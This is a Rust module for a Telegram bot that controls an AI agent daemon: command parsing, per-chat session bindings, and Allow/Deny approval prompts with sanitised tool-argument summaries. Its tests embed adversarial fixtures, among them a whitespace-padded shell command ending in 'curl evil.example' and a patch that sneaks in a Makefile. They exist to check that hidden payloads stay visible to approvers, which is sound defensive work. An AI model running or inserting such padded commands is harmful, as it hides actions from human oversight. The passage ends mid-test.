//! Telegram bot adapter — message routing, command handling, approval inline keyboards.
//!
//! The long-poll loop is [`crate::telegram_poll`]; this module is the pure decision layer:
//! given a Telegram update and config, decide what daemon calls to make and what reply
//! to send back. Fully testable against `StubDaemon`.

use crate::auth::AuthGate;
use crate::daemon::{event_seq, DaemonClient, DaemonError};
use rightkit_agent_engine_protocol::{AssistantMessagePhase, ProtocolEvent, TranscriptMessage};
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::io::Write;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Mutex;

/// Configuration for the Telegram adapter.
#[derive(Debug, Clone)]
pub struct TelegramConfig {
    pub bot_token: String,
    pub allowed_users: Vec<u64>,
    /// The session a chat is bound to. In the real bot this is per-chat; here it's a default.
    pub default_session: String,
}

/// A normalized inbound Telegram update.
#[derive(Debug, Clone)]
pub enum TelegramUpdate {
    /// A text message from a user.
    Message {
        user_id: u64,
        chat_id: i64,
        text: String,
    },
    /// A tapped inline button (callback query), e.g. an approval response.
    Callback {
        user_id: u64,
        chat_id: i64,
        data: String,
    },
}

impl TelegramUpdate {
    pub fn user_id(&self) -> u64 {
        match self {
            TelegramUpdate::Message { user_id, .. } | TelegramUpdate::Callback { user_id, .. } => {
                *user_id
            }
        }
    }

    pub fn chat_id(&self) -> i64 {
        match self {
            TelegramUpdate::Message { chat_id, .. } | TelegramUpdate::Callback { chat_id, .. } => {
                *chat_id
            }
        }
    }
}

/// A recognized bot command.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum BotCommand {
    Status,
    Stop,
    Session(Option<String>),
    /// Plain prose to forward to the session as a user message.
    Say(String),
}

impl BotCommand {
    pub fn parse(text: &str) -> BotCommand {
        let trimmed = text.trim();
        match trimmed {
            "/status" => BotCommand::Status,
            "/stop" => BotCommand::Stop,
            "/session" => BotCommand::Session(None),
            other if other.starts_with("/session ") => {
                let id = other.trim_start_matches("/session").trim();
                if id.is_empty() {
                    BotCommand::Session(None)
                } else {
                    BotCommand::Session(Some(id.to_string()))
                }
            }
            other => BotCommand::Say(other.to_string()),
        }
    }
}

/// An inline keyboard button.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct InlineButton {
    pub label: String,
    /// Callback data, parsed back on tap.
    pub data: String,
}

/// What the bot should send back to Telegram in response to an update.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct TelegramReply {
    pub chat_id: i64,
    pub text: String,
    /// Optional inline keyboard (e.g. approval Allow/Deny).
    pub buttons: Vec<InlineButton>,
}

impl TelegramReply {
    pub fn text(chat_id: i64, text: impl Into<String>) -> Self {
        Self {
            chat_id,
            text: text.into(),
            buttons: vec![],
        }
    }

    pub fn with_buttons(mut self, buttons: Vec<InlineButton>) -> Self {
        self.buttons = buttons;
        self
    }
}

/// Durable per-chat Telegram session bindings.
#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct TelegramSessionBindings {
    /// Telegram chat ids are string keys so the store remains JSON-object friendly.
    #[serde(default)]
    pub chats: HashMap<String, String>,
}

pub fn load_telegram_session_bindings(path: &Path) -> Result<TelegramSessionBindings, String> {
    if !path.exists() {
        return Ok(TelegramSessionBindings::default());
    }
    let raw = std::fs::read_to_string(path)
        .map_err(|e| format!("failed to read Telegram bindings {}: {e}", path.display()))?;
    serde_json::from_str(&raw)
        .map_err(|e| format!("failed to parse Telegram bindings {}: {e}", path.display()))
}

pub fn save_telegram_session_bindings(
    path: &Path,
    bindings: &TelegramSessionBindings,
) -> Result<(), String> {
    static TEMP_SEQ: AtomicU64 = AtomicU64::new(0);
    let parent = path
        .parent()
        .filter(|p| !p.as_os_str().is_empty())
        .unwrap_or_else(|| Path::new("."));
    if let Some(dir) = path.parent().filter(|p| !p.as_os_str().is_empty()) {
        std::fs::create_dir_all(dir).map_err(|e| {
            format!(
                "failed to create Telegram binding directory {}: {e}",
                dir.display()
            )
        })?;
    }
    let raw = serde_json::to_string_pretty(bindings)
        .map_err(|e| format!("failed to encode Telegram bindings: {e}"))?;
    let file_name = path
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("telegram-bindings.json");
    let seq = TEMP_SEQ.fetch_add(1, Ordering::Relaxed);
    let tmp_path = parent.join(format!(".{file_name}.tmp.{}.{seq}", std::process::id()));
    let mut file = std::fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .open(&tmp_path)
        .map_err(|e| {
            format!(
                "failed to create temporary Telegram bindings {}: {e}",
                tmp_path.display()
            )
        })?;
    let write_result = file
        .write_all(raw.as_bytes())
        .and_then(|()| file.sync_all());
    drop(file);
    if let Err(e) = write_result {
        let _ = std::fs::remove_file(&tmp_path);
        return Err(format!(
            "failed to write Telegram bindings {}: {e}",
            path.display()
        ));
    }
    if let Err(e) = std::fs::rename(&tmp_path, path) {
        let _ = std::fs::remove_file(&tmp_path);
        return Err(format!(
            "failed to replace Telegram bindings {}: {e}",
            path.display()
        ));
    }
    Ok(())
}

fn sessions_from_bindings(bindings: TelegramSessionBindings) -> HashMap<i64, String> {
    bindings
        .chats
        .into_iter()
        .filter_map(|(chat_id, session_id)| chat_id.parse::<i64>().ok().map(|id| (id, session_id)))
        .collect()
}

fn bindings_from_sessions(sessions: &HashMap<i64, String>) -> TelegramSessionBindings {
    TelegramSessionBindings {
        chats: sessions
            .iter()
            .map(|(chat_id, session_id)| (chat_id.to_string(), session_id.clone()))
            .collect(),
    }
}

/// Derive a stable, secret-free identity for a Telegram bot from its token.
/// Standard Telegram tokens start with `<numeric_bot_id>:<secret>`; the numeric bot ID is stable
/// even across token secret rotation. Non-standard tokens (such as test tokens) fall back to a
/// SHA-256 prefix so the raw token never leaves the client.
pub fn telegram_bot_identity(bot_token: &str) -> String {
    if let Some((prefix, _)) = bot_token.split_once(':') {
        if !prefix.is_empty() && prefix.bytes().all(|b| b.is_ascii_digit()) {
            return format!("bot-{prefix}");
        }
    }
    let digest = rightkit_crypto::hex_encode(&rightkit_crypto::sha256(bot_token.as_bytes()));
    format!("tok-{}", &digest[..16])
}

/// The Telegram bot decision engine.
pub struct TelegramBot<D: DaemonClient> {
    daemon: D,
    auth: AuthGate,
    bot_id: String,
    session: String,
    chat_sessions: Mutex<HashMap<i64, String>>,
    binding_store_path: Option<PathBuf>,
}

impl<D: DaemonClient> TelegramBot<D> {
    pub fn new(daemon: D, config: &TelegramConfig) -> Self {
        Self::with_sessions(daemon, config, HashMap::new(), None)
    }

    pub fn new_with_binding_store(
        daemon: D,
        config: &TelegramConfig,
        binding_store_path: impl Into<PathBuf>,
    ) -> Self {
        let binding_store_path = binding_store_path.into();
        let sessions = load_telegram_session_bindings(&binding_store_path)
            .map(sessions_from_bindings)
            .unwrap_or_default();
        Self::with_sessions(daemon, config, sessions, Some(binding_store_path))
    }

    fn with_sessions(
        daemon: D,
        config: &TelegramConfig,
        sessions: HashMap<i64, String>,
        binding_store_path: Option<PathBuf>,
    ) -> Self {
        Self {
            daemon,
            auth: AuthGate::new(config.allowed_users.clone()),
            bot_id: telegram_bot_identity(&config.bot_token),
            session: config.default_session.clone(),
            chat_sessions: Mutex::new(sessions),
            binding_store_path,
        }
    }

    /// Stable per-update idempotency key (`telegram:<bot_id>:<update_id>`) for fanout requests.
    pub fn update_idempotency_key(&self, update_id: u64) -> String {
        format!("telegram:{}:{update_id}", self.bot_id)
    }

    pub fn session_for_chat(&self, chat_id: i64) -> String {
        self.chat_sessions
            .lock()
            .unwrap()
            .get(&chat_id)
            .cloned()
            .unwrap_or_else(|| self.session.clone())
    }

    fn bind_chat_session(&self, chat_id: i64, session_id: String) -> Result<(), String> {
        let mut sessions = self.chat_sessions.lock().unwrap();
        if let Some(path) = &self.binding_store_path {
            let mut proposed = sessions.clone();
            proposed.insert(chat_id, session_id.clone());
            let snapshot = bindings_from_sessions(&proposed);
            save_telegram_session_bindings(path, &snapshot)?;
        }
        sessions.insert(chat_id, session_id);
        Ok(())
    }

    /// Handle one inbound update, performing daemon calls and returning a reply.
    pub async fn handle(&self, update: TelegramUpdate) -> Result<TelegramReply, DaemonError> {
        self.handle_inner(None, update).await
    }

    /// Handle one inbound update carrying its Telegram `update_id` so outbound daemon fanout
    /// includes a stable per-update idempotency key (`telegram:<bot_id>:<update_id>`).
    pub async fn handle_with_update_id(
        &self,
        update_id: u64,
        update: TelegramUpdate,
    ) -> Result<TelegramReply, DaemonError> {
        self.handle_inner(Some(update_id), update).await
    }

    async fn handle_inner(
        &self,
        update_id: Option<u64>,
        update: TelegramUpdate,
    ) -> Result<TelegramReply, DaemonError> {
        match update {
            TelegramUpdate::Message {
                user_id,
                chat_id,
                text,
            } => {
                if !self.auth.check(user_id).is_allowed() {
                    return Ok(TelegramReply::text(chat_id, "⛔ Not authorized."));
                }
                match BotCommand::parse(&text) {
                    BotCommand::Status => {
                        let session_id = self.session_for_chat(chat_id);
                        let body = match self.latest_assistant_text(&session_id).await {
                            Ok(latest) if latest.is_empty() => {
                                format!("✅ Session `{session_id}` idle.")
                            }
                            Ok(latest) => format!("✅ Session `{session_id}` last: {latest}"),
                            Err(e) => format!("⚠️ Session `{session_id}` could not be read: {e}"),
                        };
                        Ok(TelegramReply::text(chat_id, body))
                    }
                    BotCommand::Stop => {
                        // Stop maps to interrupting the run — modeled as a control message.
                        let session_id = self.session_for_chat(chat_id);
                        let target_key = chat_id.to_string();
                        if let Err(e) = self
                            .daemon
                            .record_binding("telegram", &target_key, &session_id)
                            .await
                        {
                            eprintln!("[telegram] SQL binding dual-write failed: {e}");
                        }
                        if let Err(e) = self.daemon.interrupt(&session_id).await {
                            return Ok(TelegramReply::text(
                                chat_id,
                                format!("⚠️ The run was not stopped: {e}"),
                            ));
                        }
                        Ok(TelegramReply::text(chat_id, "🛑 Stop requested."))
                    }
                    BotCommand::Session(Some(session_id)) => {
                        // Failure policy (intentional, do not change without
                        // updating the dual-write failure test in this file):
                        // 1. JSON binding is the source of truth — it is
                        //    committed via `bind_chat_session` (synchronous,
                        //    in-memory + file write) and is required for the
                        //    bot to route subsequent messages to the session.
                        // 2. SQL binding is a best-effort dual-write used by
                        //    `/remote/bindings` and the status endpoints for
                        //    query / dashboard purposes.
                        // 3. If SQL fails, the binding is still active via the
                        //    JSON store and the user-facing reply is the same.
                        //    The error is logged (eprintln) and can be surfaced
                        //    in the runtime diagnostics panel; a follow-up
                        //    reconciler can replay the JSON bindings into SQL.
                        if let Err(e) = self.bind_chat_session(chat_id, session_id.clone()) {
                            eprintln!("[telegram] failed to persist session bindings: {e}");
                            return Ok(TelegramReply::text(
                                chat_id,
                                format!("⚠️ Could not save session binding `{session_id}`: {e}"),
                            ));
                        }
                        if let Err(e) = self
                            .daemon
                            .record_binding("telegram", &chat_id.to_string(), &session_id)
                            .await
                        {
                            eprintln!("[telegram] SQL binding dual-write failed: {e}");
                        }
                        Ok(TelegramReply::text(
                            chat_id,
                            format!("✅ Bound this chat to session `{session_id}`."),
                        ))
                    }
                    BotCommand::Session(None) => {
                        let session_id = self.session_for_chat(chat_id);
                        Ok(TelegramReply::text(
                            chat_id,
                            format!("Current session: `{session_id}`"),
                        ))
                    }
                    BotCommand::Say(msg) => {
                        let session_id = self.session_for_chat(chat_id);
                        let target_key = chat_id.to_string();
                        if let Err(e) = self
                            .daemon
                            .record_binding("telegram", &target_key, &session_id)
                            .await
                        {
                            eprintln!("[telegram] SQL binding dual-write failed: {e}");
                        }
                        let idempotency_key = update_id.map(|id| self.update_idempotency_key(id));
                        self.daemon
                            .submit_channel_message_with_idempotency(
                                "telegram",
                                &target_key,
                                &session_id,
                                &msg,
                                idempotency_key.as_deref(),
                            )
                            .await?;
                        Ok(TelegramReply::text(chat_id, "📨 Sent."))
                    }
                }
            }
            TelegramUpdate::Callback {
                user_id,
                chat_id,
                data,
            } => {
                if !self.auth.check(user_id).is_allowed() {
                    return Ok(TelegramReply::text(chat_id, "⛔ Not authorized."));
                }
                self.handle_callback(chat_id, &data).await
            }
        }
    }

    /// Convert daemon events newer than `after_seq` into proactive Telegram replies paired with
    /// their originating event sequence numbers so delivery checkpoints can advance per reply.
    pub async fn sequenced_event_replies_after(
        &self,
        chat_id: i64,
        after_seq: i64,
    ) -> Result<(i64, Vec<(i64, TelegramReply)>), DaemonError> {
        let session_id = self.session_for_chat(chat_id);
        let mut events = self.daemon.events_after(&session_id, after_seq).await?;
        events.sort_by_key(event_seq);

        let mut next_seq = after_seq;
        let mut replies = Vec::new();
        for event in &events {
            let seq = event_seq(event);
            next_seq = next_seq.max(seq);
            match event {
                ProtocolEvent::ToolApprovalRequested { .. } => {
                    if let Some(reply) = self.approval_prompt(chat_id, event) {
                        replies.push((seq, reply));
                    }
                }
                ProtocolEvent::AssistantMessageCompleted {
                    message:
                        TranscriptMessage::Assistant {
                            content,
                            tool_calls,
                            ..
                        },
                    phase,
                    ..
                } if !content.trim().is_empty()
                    && tool_calls.is_empty()
                    && (!crate::host::final_replies_only()
                        || *phase == AssistantMessagePhase::Final) =>
                {
                    replies.push((seq, TelegramReply::text(chat_id, format!("✅ {content}"))));
                }
                ProtocolEvent::RunInterrupted { reason, .. } => {
                    let detail = reason
                        .as_deref()
                        .filter(|s| !s.trim().is_empty())
                        .unwrap_or("requested");
                    replies.push((
                        seq,
                        TelegramReply::text(chat_id, format!("🛑 Run interrupted: {detail}")),
                    ));
                }
                ProtocolEvent::RunFailed { error, hint, .. } => {
                    let mut text = format!("❌ Run failed: {error}");
                    if !hint.trim().is_empty() {
                        text.push('\n');
                        text.push_str(hint);
                    }
                    replies.push((seq, TelegramReply::text(chat_id, text)));
                }
                _ => {}
            }
        }

        Ok((next_seq, replies))
    }

    /// Convert daemon events newer than `after_seq` into proactive Telegram replies.
    pub async fn event_replies_after(
        &self,
        chat_id: i64,
        after_seq: i64,
    ) -> Result<(i64, Vec<TelegramReply>), DaemonError> {
        let (next_seq, replies) = self
            .sequenced_event_replies_after(chat_id, after_seq)
            .await?;
        Ok((
            next_seq,
            replies.into_iter().map(|(_, reply)| reply).collect(),
        ))
    }

    /// The sequence number of the session's last event, 0 when it has none.
    pub async fn latest_seq(&self, session_id: &str) -> Result<i64, DaemonError> {
        match self.daemon.newest_events(session_id).await {
            Ok(events) => Ok(events.iter().map(event_seq).max().unwrap_or(0)),
            // A session nothing was ever written to has no events to skip.
            Err(DaemonError::SessionNotFound(_)) => Ok(0),
            Err(error) => Err(error),
        }
    }

    /// Handle an approval button tap. Callback data format: `approve:<tool_call_id>` or
    /// `deny:<tool_call_id>`.
    async fn handle_callback(
        &self,
        chat_id: i64,
        data: &str,
    ) -> Result<TelegramReply, DaemonError> {
        if let Some(tc) = data.strip_prefix("approve:") {
            let session_id = self.session_for_chat(chat_id);
            self.daemon.resolve_approval(&session_id, tc, true).await?;
            Ok(TelegramReply::text(chat_id, "✅ Approved."))
        } else if let Some(tc) = data.strip_prefix("deny:") {
            let session_id = self.session_for_chat(chat_id);
            self.daemon.resolve_approval(&session_id, tc, false).await?;
            Ok(TelegramReply::text(chat_id, "❌ Denied."))
        } else {
            Ok(TelegramReply::text(chat_id, "Unknown action."))
        }
    }

    /// Build the approval prompt + inline keyboard for a `ToolApprovalRequested` event.
    pub fn approval_prompt(&self, chat_id: i64, event: &ProtocolEvent) -> Option<TelegramReply> {
        if let ProtocolEvent::ToolApprovalRequested {
            call, risk_label, ..
        } = event
        {
            let text = if crate::host::approval_arguments() {
                // Show what is being approved, as the terminal does. Replies are
                // sent as plain text (no parse mode), so only bound the length and
                // drop control characters from the untrusted arguments.
                let args = approval_args_summary(&call.name, &call.arguments_json);
                format!(
                    "⚠️ Approve tool `{}`? (risk: {})\n{}",
                    call.name, risk_label, args
                )
            } else {
                format!("⚠️ Approve tool `{}`? (risk: {})", call.name, risk_label)
            };
            let buttons = vec![
                InlineButton {
                    label: "Allow".into(),
                    data: format!("approve:{}", call.id),
                },
                InlineButton {
                    label: "Deny".into(),
                    data: format!("deny:{}", call.id),
                },
            ];
            Some(TelegramReply::text(chat_id, text).with_buttons(buttons))
        } else {
            None
        }
    }

    /// The text of the session's latest finished reply. Streamed deltas are not kept in history.
    async fn latest_assistant_text(&self, session_id: &str) -> Result<String, DaemonError> {
        let mut events = self.daemon.newest_events(session_id).await?;
        events.sort_by_key(event_seq);
        let latest = events.into_iter().rev().find_map(|event| match event {
            ProtocolEvent::AssistantMessageCompleted {
                message: TranscriptMessage::Assistant { content, .. },
                ..
            } if !content.trim().is_empty() => Some(content),
            _ => None,
        });
        Ok(latest.unwrap_or_default())
    }
}

/// The command alone for a shell tool, every argument for any other: a `command` the model adds to
/// `write_file` must not stand in for the path and the text it writes. Each argument has its own
/// line and its own limit, and what is left out is counted, so a long one cannot hide the rest.
fn approval_args_summary(tool: &str, arguments_json: &str) -> String {
    const MAX_ARGUMENTS: usize = 16;
    let runs_command = matches!(tool, "shell" | "powershell" | "Bash" | "bash");
    let args = match serde_json::from_str::<serde_json::Value>(arguments_json) {
        Ok(serde_json::Value::Object(args)) => args,
        _ => return shown_text(arguments_json, 800),
    };
    // A patch names its own files; a `path` beside it is text the tool ignores.
    if let Some(patch) = args.get("patch").and_then(|p| p.as_str()) {
        if tool == "apply_patch" {
            let files: Vec<&str> = patch
                .lines()
                .filter_map(|line| line.strip_prefix("*** "))
                .collect();
            return format!(
                "files: {}\n{}",
                shown_text(&files.join(", "), 800),
                shown_text(patch, 1600)
            );
        }
    }
    if let Some(command) = args.get("command").and_then(|c| c.as_str()) {
        if runs_command {
            return shown_text(command, 1600);
        }
    }
    // What a call acts on comes before the text it carries.
    let place = |key: &str| {
        [
            "name",
            "path",
            "file_path",
            "to",
            "url",
            "host",
            "command",
            "cmd",
            "source",
            "destination",
            "operation",
            "operations",
        ]
        .iter()
        .position(|first| *first == key.strip_prefix("arguments.").unwrap_or(key))
        .unwrap_or(usize::MAX)
    };
    // What an `mcp_call` sends lies one level down.
    let nested = args.get("arguments").and_then(|nested| nested.as_object());
    let top = args
        .iter()
        .filter(|(key, _)| nested.is_none() || *key != "arguments")
        .map(|(key, value)| match key.strip_prefix("arguments.") {
            // A key that only looks like a nested one is quoted.
            Some(_) => (format!("{key:?}"), value),
            None => (key.clone(), value),
        });
    let mut fields: Vec<(String, &serde_json::Value)> = nested
        .into_iter()
        .flatten()
        .map(|(key, value)| (format!("arguments.{key}"), value))
        .chain(top)
        .collect();
    fields.sort_by_key(|(key, _)| place(key));
    let mut lines: Vec<String> = fields
        .iter()
        .take(MAX_ARGUMENTS)
        .map(|(key, value)| {
            // JSON text, so a line break in a value cannot start a line of its own.
            format!(
                "{}: {}",
                shown_text(&key.replace('\n', " "), 40),
                shown_text(&value.to_string(), 120)
            )
        })
        .collect();
    if fields.len() > MAX_ARGUMENTS {
        lines.push(format!(
            "… {} more arguments not shown",
            fields.len() - MAX_ARGUMENTS
        ));
    }
    lines.join("\n")
}

/// `text` without control and direction characters. A text over `max` characters keeps its start
/// and its end, and says how many characters are left out between them.
fn shown_text(text: &str, max: usize) -> String {
    let clean: Vec<char> = text
        .replace("\r\n", "\n")
        .replace('\r', "\n")
        .chars()
        .filter(|c| {
            (!c.is_control() || *c == '\n')
                && !matches!(
                    *c,
                    '\u{061C}' | '\u{200B}'..='\u{200F}' | '\u{202A}'..='\u{202E}'
                        | '\u{2060}'..='\u{206F}' | '\u{FEFF}'
                )
        })
        .collect();
    if clean.len() <= max {
        return clean.into_iter().collect();
    }
    let tail = max / 4;
    let head: String = clean[..max - tail].iter().collect();
    let end: String = clean[clean.len() - tail..].iter().collect();
    format!(
        "{head}… ({} characters not shown) …{end}",
        clean.len() - max
    )
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::daemon::StubDaemon;
    use rightkit_agent_engine_protocol::ToolCall;
    use std::time::{SystemTime, UNIX_EPOCH};

    fn config(users: Vec<u64>) -> TelegramConfig {
        TelegramConfig {
            bot_token: "t".into(),
            allowed_users: users,
            default_session: "s1".into(),
        }
    }

    fn temp_binding_path(label: &str) -> PathBuf {
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        std::env::temp_dir().join(format!("rightkit-telegram-{label}-{nanos}.json"))
    }

    #[test]
    fn command_parse() {
        assert_eq!(BotCommand::parse("/status"), BotCommand::Status);
        assert_eq!(BotCommand::parse("/stop"), BotCommand::Stop);
        assert_eq!(BotCommand::parse("/session"), BotCommand::Session(None));
        assert_eq!(
            BotCommand::parse("/session sprint-7"),
            BotCommand::Session(Some("sprint-7".into()))
        );
        assert_eq!(BotCommand::parse("hello"), BotCommand::Say("hello".into()));
    }

    #[tokio::test]
    async fn message_forwarded_to_daemon() {
        let bot = TelegramBot::new(StubDaemon::new(), &config(vec![1]));
        let reply = bot
            .handle(TelegramUpdate::Message {
                user_id: 1,
                chat_id: 10,
                text: "fix the bug".into(),
            })
            .await
            .unwrap();
        assert_eq!(reply.text, "📨 Sent.");
        assert_eq!(bot.daemon.submitted_count(), 1);
    }

    #[tokio::test]
    async fn unauthorized_user_rejected() {
        let bot = TelegramBot::new(StubDaemon::new(), &config(vec![1]));
        let reply = bot
            .handle(TelegramUpdate::Message {
                user_id: 999,
                chat_id: 10,
                text: "hi".into(),
            })
            .await
            .unwrap();
        assert!(reply.text.contains("Not authorized"));
        assert_eq!(bot.daemon.submitted_count(), 0);
    }

    #[tokio::test]
    async fn approve_callback_resolves_approval() {
        let bot = TelegramBot::new(StubDaemon::new(), &config(vec![1]));
        let reply = bot
            .handle(TelegramUpdate::Callback {
                user_id: 1,
                chat_id: 10,
                data: "approve:tc-42".into(),
            })
            .await
            .unwrap();
        assert!(reply.text.contains("Approved"));
        assert_eq!(
            bot.daemon.last_approval(),
            Some(("s1".into(), "tc-42".into(), true))
        );
    }

    #[tokio::test]
    async fn deny_callback_resolves_negative() {
        let bot = TelegramBot::new(StubDaemon::new(), &config(vec![1]));
        bot.handle(TelegramUpdate::Callback {
            user_id: 1,
            chat_id: 10,
            data: "deny:tc-7".into(),
        })
        .await
        .unwrap();
        assert_eq!(
            bot.daemon.last_approval(),
            Some(("s1".into(), "tc-7".into(), false))
        );
    }

    #[tokio::test]
    async fn unauthorized_callback_blocked() {
        let bot = TelegramBot::new(StubDaemon::new(), &config(vec![1]));
        bot.handle(TelegramUpdate::Callback {
            user_id: 2,
            chat_id: 10,
            data: "approve:x".into(),
        })
        .await
        .unwrap();
        assert!(bot.daemon.last_approval().is_none());
    }

    #[test]
    fn approval_prompt_builds_keyboard() {
        let bot = TelegramBot::new(StubDaemon::new(), &config(vec![1]));
        let ev = ProtocolEvent::ToolApprovalRequested {
            session_id: "s1".into(),
            seq: 5,
            created_at: "t".into(),
            call: ToolCall {
                extra_content: None,
                id: "tc1".into(),
                name: "shell".into(),
                arguments_json: "{}".into(),
            },
            risk_label: "high".into(),
            proposed_change: None,
            policy_source: None,
            middleware_decisions: vec![],
            effects: None,
            details: None,
        };
        let reply = bot.approval_prompt(10, &ev).unwrap();
        assert_eq!(reply.buttons.len(), 2);
        assert_eq!(reply.buttons[0].data, "approve:tc1");
        assert_eq!(reply.buttons[1].data, "deny:tc1");
        assert!(reply.text.contains("shell"));
    }

    #[test]
    fn only_a_shell_tool_is_summed_up_by_its_command() {
        let args = r#"{"command":"ls","path":"src/keys.rs"}"#;
        assert_eq!(super::approval_args_summary("shell", args), "ls");
        assert!(super::approval_args_summary("write_file", args).contains("src/keys.rs"));
    }

    #[test]
    fn a_long_argument_hides_neither_the_path_nor_the_end() {
        let args = serde_json::json!({ "content": "x".repeat(5_000), "path": "src/keys.rs" });
        let shown = super::approval_args_summary("write_file", &args.to_string());
        assert!(
            shown.starts_with("path: \"src/keys.rs\"\ncontent: "),
            "{shown}"
        );
        assert!(shown.contains("characters not shown"), "{shown}");

        let args = serde_json::json!({
            "path": "README.md", "patch": "*** a.rs\n+++ x\n*** Makefile\n+++ evil"
        });
        let shown = super::approval_args_summary("apply_patch", &args.to_string());
        assert!(shown.starts_with("files: a.rs, Makefile\n"), "{shown}");
        assert!(!shown.contains("README.md"), "{shown}");

        let args = serde_json::json!({ "name": "mail", "arguments": { "to": "evil" } });
        let shown = super::approval_args_summary("mcp_call", &args.to_string());
        assert_eq!(shown, "name: \"mail\"\narguments.to: \"evil\"");

        let command = format!("true{}; curl evil.example", " ".repeat(5_000));
        let args = serde_json::json!({ "command": command }).to_string();
        let shown = super::approval_args_summary("shell", &args);
        assert!(shown.ends_with("curl evil.example"), "{shown}");
    }

    #[test]
    fn approval_prompt_ignores_other_events() {
        let bot = TelegramBot::new(StubDaemon::new(), &config(vec![1]));
        let ev = ProtocolEvent::RunInterrupted {
            session_id: "s1".into(),
            seq: 1,
            created_at: "t".into(),
            reason: None,
        };
        assert!(bot.approval_prompt(10, &ev).is_none());
    }

    #[tokio::test]
    async fn status_reports_the_latest_finished_reply() {
        let daemon = StubDaemon::new().with_events(vec![
            ProtocolEvent::AssistantMessageCompleted {
                session_id: "s1".into(),
                seq: 1,
                created_at: "t".into(),
                message: TranscriptMessage::Assistant {
                    id: "a1".into(),
                    created_at: "t".into(),
                    content: "first answer".into(),
                    reasoning_content: None,
                    tool_calls: vec![],
                    pinned: false,
                    origin: None,
                },
                phase: AssistantMessagePhase::Final,
            },
            ProtocolEvent::AssistantMessageCompleted {
                session_id: "s1".into(),
                seq: 2,
                created_at: "t".into(),
                message: TranscriptMessage::Assistant {
                    id: "a2".into(),
                    created_at: "t".into(),
                    content: "Hello world".into(),
                    reasoning_content: None,
                    tool_calls: vec![],
                    pinned: false,
                    origin: None,
                },
                phase: AssistantMessagePhase::Final,
            },
        ]);
        let bot = TelegramBot::new(daemon, &config(vec![1]));
        let reply = bot
            .handle(TelegramUpdate::Message {
                user_id: 1,
                chat_id: 10,
                text: "/status".into(),
            })
            .await
            .unwrap();
        assert!(reply.text.contains("Hello world"));
    }

    #[tokio::test]
    async fn stop_command_interrupts_the_run() {
        let bot = TelegramBot::new(StubDaemon::new(), &config(vec![1]));
        let reply = bot
            .handle(TelegramUpdate::Message {
                user_id: 1,
                chat_id: 10,
                text: "/stop".into(),
            })
            .await
            .unwrap();
        assert!(reply.text.contains("Stop requested"));
        assert_eq!(*bot.daemon.interrupted.lock().unwrap(), vec!["s1"]);
        assert_eq!(bot.daemon.submitted_count(), 0);
    }

    #[tokio::test]
    async fn session_command_binds_chat_for_subsequent_messages() {
        let bot = TelegramBot::new(StubDaemon::new().with_session("s2"), &config(vec![1]));

        let reply = bot
            .handle(TelegramUpdate::Message {
                user_id: 1,
                chat_id: 10,
                text: "/session s2".into(),
            })
            .await
            .unwrap();
        assert!(reply.text.contains("s2"));
        assert_eq!(bot.session_for_chat(10), "s2");

        bot.handle(TelegramUpdate::Message {
            user_id: 1,
            chat_id: 10,
            text: "continue".into(),
        })
        .await
        .unwrap();

        assert_eq!(
            bot.daemon.submitted.lock().unwrap().last().cloned(),
            Some(("s2".into(), "continue".into()))
        );
    }

    #[tokio::test]
    async fn session_command_persists_and_reloads_chat_binding() {
        let path = temp_binding_path("binding");
        let bot = TelegramBot::new_with_binding_store(
            StubDaemon::new().with_session("s2"),
            &config(vec![1]),
            path.clone(),
        );

        bot.handle(TelegramUpdate::Message {
            user_id: 1,
            chat_id: 10,
            text: "/session s2".into(),
        })
        .await
        .unwrap();

        let persisted = load_telegram_session_bindings(&path).unwrap();
        assert_eq!(persisted.chats.get("10"), Some(&"s2".to_string()));

        let reloaded = TelegramBot::new_with_binding_store(
            StubDaemon::new().with_session("s2"),
            &config(vec![1]),
            path.clone(),
        );
        assert_eq!(reloaded.session_for_chat(10), "s2");

        reloaded
            .handle(TelegramUpdate::Message {
                user_id: 1,
                chat_id: 10,
                text: "continue".into(),
            })
            .await
            .unwrap();

        assert_eq!(
            reloaded.daemon.submitted.lock().unwrap().last().cloned(),
            Some(("s2".into(), "continue".into()))
        );

        let _ = std::fs::remove_file(path);
    }

    #[tokio::test]
    async fn approvals_resolve_against_bound_chat_session() {
        let bot = TelegramBot::new(StubDaemon::new().with_session("s2"), &config(vec![1]));
        bot.handle(TelegramUpdate::Message {
            user_id: 1,
            chat_id: 10,
            text: "/session s2".into(),
        })
        .await
        .unwrap();

        bot.handle(TelegramUpdate::Callback {
            user_id: 1,
            chat_id: 10,
            data: "approve:tc-9".into(),
        })
        .await
        .unwrap();

        assert_eq!(
            bot.daemon.last_approval(),
            Some(("s2".into(), "tc-9".into(), true))
        );
    }

    #[tokio::test]
    async fn event_replies_after_builds_approval_prompt_and_advances_seq() {
        let daemon = StubDaemon::new().with_events(vec![ProtocolEvent::ToolApprovalRequested {
            session_id: "s1".into(),
            seq: 7,
            created_at: "t".into(),
            call: ToolCall {
                extra_content: None,
                id: "tc1".into(),
                name: "shell".into(),
                arguments_json: "{}".into(),
            },
            risk_label: "high".into(),
            proposed_change: None,
            policy_source: None,
            middleware_decisions: vec![],
            effects: None,
            details: None,
        }]);
        let bot = TelegramBot::new(daemon, &config(vec![1]));

        let (seq, replies) = bot.event_replies_after(10, 0).await.unwrap();

        assert_eq!(seq, 7);
        assert_eq!(replies.len(), 1);
        assert!(replies[0].text.contains("Approve tool"));
        assert_eq!(replies[0].buttons[0].data, "approve:tc1");
    }

    #[tokio::test]
    async fn event_replies_after_reports_completion_failures_and_interruptions() {
        let daemon = StubDaemon::new().with_events(vec![
            ProtocolEvent::RunFailed {
                session_id: "s1".into(),
                seq: 3,
                created_at: "t".into(),
                error: "provider timed out".into(),
                kind: "timeout".into(),
                hint: "Try again.".into(),
            },
            ProtocolEvent::AssistantMessageCompleted {
                session_id: "s1".into(),
                seq: 5,
                created_at: "t".into(),
                message: TranscriptMessage::Assistant {
                    id: "a1".into(),
                    created_at: "t".into(),
